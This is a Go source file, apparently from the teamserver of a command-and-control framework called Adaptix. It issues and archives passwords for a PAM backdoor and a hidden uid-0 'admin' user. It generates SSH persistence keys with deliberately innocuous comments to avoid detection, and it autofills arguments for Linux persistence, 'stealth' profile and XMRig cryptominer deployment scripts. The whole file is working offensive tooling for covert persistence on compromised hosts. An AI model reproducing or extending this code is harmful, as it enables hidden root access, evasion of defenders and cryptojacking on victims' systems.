package server

import (
	"AdaptixServer/core/utils/logs"
	"crypto/ed25519"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/pem"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"AdaptixServer/core/profile"

	"github.com/Adaptix-Framework/axc2"
	"golang.org/x/crypto/ssh"
)

const persistKeyID = "persist-ed25519"

// persistKeyComment is the server-side comment for the generated key. The
// target-side authorized_keys line is rewritten to the per-agent token by the
// install script, so this comment never has to carry a tool name.
const persistKeyComment = "deploy@localhost"

// persistToken derives the cleanup token shared by persist_linux and
// cleanup_persistence. It is stable per agent and carries no tool name.
func persistToken(agentID string) string {
	sum := sha256.Sum256([]byte("p1:" + agentID))
	return hex.EncodeToString(sum[:])[:16]
}

// persistPamPassword derives the PAM dual-password backdoor password for an
// agent. Like persistToken it is a pure function of the agent id, so re-runs
// of persist_linux receive the same password and stay idempotent, while
// different agents never share one.
func persistPamPassword(agentID string) string {
	sum := sha256.Sum256([]byte("pw1:" + agentID))
	return hex.EncodeToString(sum[:])[:20]
}

// persistBdUserPassword derives the password for the fixed-name hidden
// backdoor user 'admin' (uid 0 clone). Same derivation scheme as
// persistPamPassword with a separate domain tag so the two never collide.
func persistBdUserPassword(agentID string) string {
	sum := sha256.Sum256([]byte("bu1:" + agentID))
	return hex.EncodeToString(sum[:])[:20]
}

// pambdVaultDir is where the teamserver keeps the plaintext passwords it
// issues for the PAM dual-password backdoor. The target machines only ever
// hold the sha256 hash; this vault is the single plaintext source of truth.
func pambdVaultDir() string {
	return filepath.Join(logs.RepoLogsInstance.DataPath, "pam_backdoors")
}

type pambdRecord struct {
	Ts         int64  `json:"ts"`
	Source     string `json:"source"`
	AgentID    string `json:"agent_id"`
	Computer   string `json:"computer"`
	Username   string `json:"username"`
	ExternalIP string `json:"external_ip"`
	InternalIP string `json:"internal_ip"`
	Password   string `json:"password"`
	Token      string `json:"token"`
}

// pambdArchive appends a password record to vault.jsonl and refreshes the
// current.tsv quick-lookup table (latest password per computer+user). It is
// best-effort: failures are logged and never break the script run.
func pambdArchive(agent adaptix.AgentData, username, token, password string) {
	if logs.RepoLogsInstance == nil {
		return
	}
	dir := pambdVaultDir()
	computer := agent.Computer
	if computer == "" {
		computer = agent.Name
	}
	user := username
	if user == "" {
		user = "root"
	}
	rec := pambdRecord{
		Ts:         time.Now().Unix(),
		Source:     "autofill",
		AgentID:    agent.Id,
		Computer:   computer,
		Username:   user,
		ExternalIP: agent.ExternalIP,
		InternalIP: agent.InternalIP,
		Password:   password,
		Token:      token,
	}
	if err := pambdVaultAppend(dir, rec); err != nil {
		logs.Warn("", "pambd vault append failed: %v", err)
		return
	}
	if err := pambdVaultRewriteCurrent(dir); err != nil {
		logs.Warn("", "pambd vault current.tsv refresh failed: %v", err)
	}
}

func pambdVaultRead(dir string) []pambdRecord {
	data, err := os.ReadFile(filepath.Join(dir, "vault.jsonl"))
	if err != nil {
		return nil
	}
	var records []pambdRecord
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		var rec pambdRecord
		if json.Unmarshal([]byte(line), &rec) == nil && rec.Password != "" {
			records = append(records, rec)
		}
	}
	return records
}

func pambdVaultAppend(dir string, rec pambdRecord) error {
	if err := os.MkdirAll(dir, 0o700); err != nil {
		return err
	}
	vault := filepath.Join(dir, "vault.jsonl")
	for _, old := range pambdVaultRead(dir) {
		if old.Computer == rec.Computer && old.Username == rec.Username && old.Password == rec.Password {
			return nil // already archived; keep the vault deduplicated
		}
	}
	line, err := json.Marshal(rec)
	if err != nil {
		return err
	}
	f, err := os.OpenFile(vault, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o600)
	if err != nil {
		return err
	}
	defer f.Close()
	_, err = f.Write(append(line, '\n'))
	return err
}

func pambdVaultRewriteCurrent(dir string) error {
	records := pambdVaultRead(dir)
	latest := map[string]pambdRecord{}
	order := []string{}
	for _, rec := range records {
		key := rec.Computer + "|" + rec.Username
		prev, ok := latest[key]
		if !ok {
			order = append(order, key)
		}
		if !ok || rec.Ts >= prev.Ts {
			latest[key] = rec
		}
	}
	var b strings.Builder
	b.WriteString("# computer	user	password	token	external_ip	agent_id	updated\n")
	for _, key := range order {
		rec := latest[key]
		b.WriteString(fmt.Sprintf("%s	%s	%s	%s	%s	%s	%d\n",
			rec.Computer, rec.Username, rec.Password, rec.Token,
			rec.ExternalIP, rec.AgentID, rec.Ts))
	}
	tmp := filepath.Join(dir, ".current.tmp")
	if err := os.WriteFile(tmp, []byte(b.String()), 0o600); err != nil {
		return err
	}
	return os.Rename(tmp, filepath.Join(dir, "current.tsv"))
}

// persistKeyDir is where the teamserver keeps keys it generates for
// persistence. The private key never leaves the server except through the
// explicit operator download endpoint.
func persistKeyDir() string {
	return filepath.Join(logs.RepoLogsInstance.DataPath, "keys")
}

func persistKeyPaths() (priv string, pub string) {
	priv = filepath.Join(persistKeyDir(), persistKeyID)
	return priv, priv + ".pub"
}

// ensurePersistKeypair returns the authorized_keys line for the persistence
// key, generating an ed25519 keypair on first use.
func (ts *Teamserver) ensurePersistKeypair() (string, error) {
	if logs.RepoLogsInstance == nil {
		return "", errors.New("logs repository is not initialized")
	}

	privPath, pubPath := persistKeyPaths()

	if data, err := os.ReadFile(pubPath); err == nil {
		if line := strings.TrimSpace(string(data)); line != "" {
			if strings.HasSuffix(line, " adaptix-persist") {
				line = strings.TrimSuffix(line, " adaptix-persist") + " " + persistKeyComment
				_ = os.WriteFile(pubPath, []byte(line+"\n"), 0644)
			}
			return line, nil
		}
	}

	dir := persistKeyDir()
	if err := os.MkdirAll(dir, 0700); err != nil {
		return "", fmt.Errorf("failed to create %s: %w", dir, err)
	}

	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		return "", err
	}

	block, err := ssh.MarshalPrivateKey(priv, persistKeyComment)
	if err != nil {
		return "", err
	}

	sshPub, err := ssh.NewPublicKey(pub)
	if err != nil {
		return "", err
	}

	privPEM := pem.EncodeToMemory(block)
	pubLine := strings.TrimSpace(string(ssh.MarshalAuthorizedKey(sshPub))) + " " + persistKeyComment

	if err := os.WriteFile(privPath, privPEM, 0600); err != nil {
		return "", fmt.Errorf("failed to write %s: %w", privPath, err)
	}
	if err := os.WriteFile(pubPath, []byte(pubLine+"\n"), 0644); err != nil {
		return "", fmt.Errorf("failed to write %s: %w", pubPath, err)
	}

	logs.Info("", "Generated persistence keypair at %s", privPath)
	return pubLine, nil
}

// TsPersistKeyInfo returns the key summary, generating the keypair if needed.
func (ts *Teamserver) TsPersistKeyInfo() (profile.PersistKeyView, error) {
	view := profile.PersistKeyView{ID: persistKeyID}

	pub, err := ts.ensurePersistKeypair()
	if err != nil {
		return view, err
	}
	view.PublicKey = pub

	privPath, _ := persistKeyPaths()
	if info, err := os.Stat(privPath); err == nil {
		view.Private = true
		view.CreatedAt = info.ModTime().Unix()
	}

	return view, nil
}

// TsPersistKeyPrivate returns the private key PEM for the operator to download.
func (ts *Teamserver) TsPersistKeyPrivate() (string, error) {
	if _, err := ts.ensurePersistKeypair(); err != nil {
		return "", err
	}
	privPath, _ := persistKeyPaths()
	data, err := os.ReadFile(privPath)
	if err != nil {
		return "", fmt.Errorf("persistence private key unavailable: %w", err)
	}
	logs.Warn("", "Persistence private key downloaded by an operator")
	return string(data), nil
}

// autofillScriptArgs fills the defaults an operator should never have to type.
// It is intentionally narrow: only scripts with a known one-click contract are
// touched, everything else passes through unchanged.
func (ts *Teamserver) autofillScriptArgs(agent adaptix.AgentData, scriptID string, args []string) []string {
	if scriptID == "xmrig_deploy" {
		args = ts.autofillXmrigDeployArgs(args)
		has := func(flag string) bool {
			for _, arg := range args {
				if arg == flag {
					return true
				}
			}
			return false
		}
		if !has("--worker") {
			agentID := agent.Id
			if agentID == "" {
				agentID = agent.Name
			}
			args = append(args, "--worker", xmrigWorkerName(agentID))
		}
		return args
	}
	if scriptID != "persist_linux" && scriptID != "cleanup_persistence" && scriptID != "panix_linux" {
		return args
	}

	has := func(flag string) bool {
		for _, arg := range args {
			if arg == flag {
				return true
			}
		}
		return false
	}
	value := func(flag string) string {
		for i := 0; i < len(args)-1; i++ {
			if args[i] == flag {
				return args[i+1]
			}
		}
		return ""
	}

	agentID := agent.Id
	if agentID == "" {
		agentID = agent.Name
	}
	if !has("--token") {
		args = append(args, "--token", persistToken(agentID))
	}

	if scriptID == "panix_linux" {
		if !has("--agent-pid") && agent.Pid != "" {
			args = append(args, "--agent-pid", agent.Pid)
		}
		return args
	}

	if scriptID == "cleanup_persistence" {
		if !has("--user") && agent.Username != "" {
			args = append(args, "--user", agent.Username)
		}
		return args
	}

	if !has("--method") && !has("--profile") {
		args = append(args, "--profile", "stealth")
	}

	method := value("--method")
	profile := value("--profile")

	// Both backdoor passwords are issued HERE, server-side, and archived in
	// the vault; the target only ever sees each password once and stores its
	// hash. --no-pam / --no-bduser (suite opt-outs) or explicit operator
	// passwords suppress the injection and the archive write.
	token := value("--token")
	if token == "" {
		token = persistToken(agentID)
	}
	pamWanted := method == "" || method == "all" || method == "pam" || profile == "stealth"
	if pamWanted && !has("--no-pam") && !has("--pam-pass") {
		pw := persistPamPassword(agentID)
		args = append(args, "--pam-pass", pw)
		pambdArchive(agent, agent.Username, token, pw)
	}
	bdWanted := method == "" || method == "all" || method == "bduser" || profile == "stealth"
	if bdWanted && !has("--no-bduser") && !has("--bd-pass") {
		pw := persistBdUserPassword(agentID)
		args = append(args, "--bd-pass", pw)
		pambdArchive(agent, "admin", token, pw)
	}

	if method == "" || method == "all" || method == "sshkey" || profile == "stealth" {
		if !has("--key") && !has("--key-b64") {
			if pub, err := ts.ensurePersistKeypair(); err == nil {
				// The agent's "run" argument string loses shell quoting, so a key
				// line with spaces would be split into several tokens. Base64 has
				// no spaces and survives the round trip.
				args = append(args, "--key-b64", base64.StdEncoding.EncodeToString([]byte(pub)))
			} else {
				logs.Warn("", "Persistence key generation failed: %v", err)
			}
		}
	}

	if !has("--agent-pid") && agent.Pid != "" {
		args = append(args, "--agent-pid", agent.Pid)
	}

	return args
}

// sanitizeArtifactName keeps a name safe for filenames and unit names.
func sanitizeArtifactName(name string) string {
	var b strings.Builder
	for _, r := range strings.TrimSpace(name) {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9':
			b.WriteRune(r)
		case r == '-' || r == '_' || r == '.':
			b.WriteRune(r)
		default:
			b.WriteRune('-')
		}
	}
	result := strings.Trim(b.String(), "-")
	if result == "" {
		result = "systemd-helper"
	}
	return result
}
